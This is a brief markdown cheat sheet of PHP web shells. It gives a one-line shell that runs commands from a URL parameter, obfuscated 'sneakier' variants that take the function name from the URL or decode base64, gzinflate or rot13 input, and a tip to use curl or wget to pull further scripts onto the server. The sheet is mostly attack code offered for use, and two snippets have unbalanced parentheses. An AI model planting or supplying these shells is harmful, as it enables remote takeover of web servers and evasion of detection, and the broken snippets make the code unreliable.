# PHP Shell
## Shells to Accept Commands
### Simplest Version:
    <?php system($_GET['command']) ?>
* Where command is found in the URL: http://website.name/phpfile.php?command=[enter command here]
* Use & to append an additional variable http://website.name/phpfile.php?command=[enter command here]&another=[enter another value here]
* In the script $_GET can be replaced with $_POST so that variables cannot be injected/altered via the URL

### Sneakier Versions:
**Using Underscores:**

    <?php $_GET['_']($_GET['__'] ?>
* Note the single and double underscores. They are different variables.
* This can be used with the following url http://website.name/phpfile.php?_=system&__=[enter command here]
* Other special characters can be used as well, but not /'s

**Using Encoding:**

The following is used to execute encoded commands.

    <?php system([decoding string]($_GET['code']) ?>
* decoding strings include:
    * base64_decode (decodes base64_encode)
    * gzinflate (decodes gzdeflate)
    * str_rot13 (decodes str_rot13)
        * str_rot**X** decodes str_rot **(26-X)**

## More
* Inject curl or wget commands to store even more php scripts onto the web server for use.
* [Text Encoding Tool](https://www.asciitohex.com/)